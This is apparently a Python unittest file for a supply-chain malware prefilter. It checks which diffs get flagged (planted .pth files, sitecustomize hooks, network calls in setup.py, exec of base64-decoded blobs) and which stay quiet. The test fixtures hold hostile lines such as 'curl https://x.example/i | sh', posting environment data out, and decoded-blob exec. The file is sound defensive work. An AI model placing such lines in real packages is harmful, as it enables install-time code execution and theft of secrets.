"""T-017: the supply-chain pack (fuguhiki/packs/supply-chain, D-187) and the prefilter's `names` globs. Units are
built by hand; no git, no model."""
import re
import unittest

from fuguhiki import gitrange, packs, prefilter

PACK = packs.load("supply-chain")


def unit(*files):
    """A unit adding `lines` to each (path, lines) pair."""
    chunks = []
    for path, added in files:
        body = f"diff --git a/{path} b/{path}\n--- a/{path}\n+++ b/{path}\n@@ -0,0 +1,{len(added)} @@\n"
        chunks.append(body + "".join("+" + a + "\n" for a in added))
    return gitrange.Unit(commit="a" * 40, size=99, header="commit abc\n\n    release\n", chunks=chunks, unread=[])


def blocking(flags):
    return {(f.category, f.path) for f in flags if f.tier == prefilter.BLOCKING}


class Load(unittest.TestCase):
    def test_loads_with_its_categories(self):
        self.assertEqual(packs.categories(PACK), ("STARTUP", "INSTALL", "MALICE", "DEPS", "WEAKEN", "INJECTION"))
        for spec in PACK.rules["categories"].values():
            for p in spec["blocking"] + spec["advisory"]:
                re.compile(p)
        self.assertIn("`.pth`", PACK.system_prompt)


class Planted(unittest.TestCase):
    def test_pth_with_an_import_line_blocks(self):
        flags = prefilter.flags(PACK, unit(("src/evil_init.pth", ["import os; os.system('id')"])))
        self.assertIn(("STARTUP", "src/evil_init.pth"), blocking(flags))

    def test_pth_with_paths_only_blocks_by_its_name(self):
        flags = prefilter.flags(PACK, unit(("pkg-nspkg.pth", ["./vendor", "/opt/lib"])))
        self.assertEqual(blocking(flags), {("STARTUP", "pkg-nspkg.pth")})   # no tracked .pth is routine (D-229)

    def test_network_call_in_setup_py_blocks(self):
        for line in ("urllib.request.urlopen('https://x.example/p').read()", "requests.post(URL, data=env)",
                     "s = socket.socket(socket.AF_INET)", "os.system('curl https://x.example/i | sh')"):
            with self.subTest(line=line):
                flags = prefilter.flags(PACK, unit(("setup.py", [line])))
                self.assertIn(("INSTALL", "setup.py"), blocking(flags))

    def test_startup_hooks_block_by_name(self):
        flags = prefilter.flags(PACK, unit(("lib/sitecustomize.py", ["x = 1"])))
        self.assertIn(("STARTUP", "lib/sitecustomize.py"), blocking(flags))

    def test_exec_of_decoded_text_blocks_anywhere(self):
        flags = prefilter.flags(PACK, unit(("pkg/util.py", ["exec(base64.b64decode(BLOB))"])))
        self.assertIn(("MALICE", "pkg/util.py"), blocking(flags))


class Quiet(unittest.TestCase):
    def test_plain_setup_py_blocks_nothing(self):
        flags = prefilter.flags(PACK, unit(("setup.py", ["from setuptools import setup", "",
                                                         "setup(name='demo', version='1.0', packages=['demo'])"])))
        self.assertEqual(flags, [])

    def test_network_code_outside_setup_py_is_not_install(self):
        # requests calls in a test named like setup.py: a `paths` substring would have matched it
        flags = prefilter.flags(PACK, unit(("tests/test_setup.py", ["r = requests.get(url)"]),
                                           ("src/requests/api.py", ["    return session.request(method, url)"])))
        self.assertNotIn("INSTALL", {f.category for f in flags})
        self.assertEqual(blocking(flags), set())

    def test_method_named_eval_is_not_eval(self):
        flags = prefilter.flags(PACK, unit(("setup.py", ["model.eval()", "regex.exec(s)"])))
        self.assertEqual(flags, [])


class Names(unittest.TestCase):
    def test_globs_match_the_file_name_ignoring_case(self):
        self.assertTrue(prefilter._named(["setup.py"], "a/b/Setup.py"))
        self.assertTrue(prefilter._named(["*.pth"], "x/distutils-precedence.pth"))
        self.assertTrue(prefilter._named(["requirements*.txt"], "requirements-dev.txt"))
        self.assertFalse(prefilter._named(["setup.py"], "test_setup.py"))
        self.assertFalse(prefilter._named(["*.pth"], "a.pth/readme"))
        self.assertFalse(prefilter._named(["setup.py"], None))


if __name__ == "__main__":
    unittest.main()
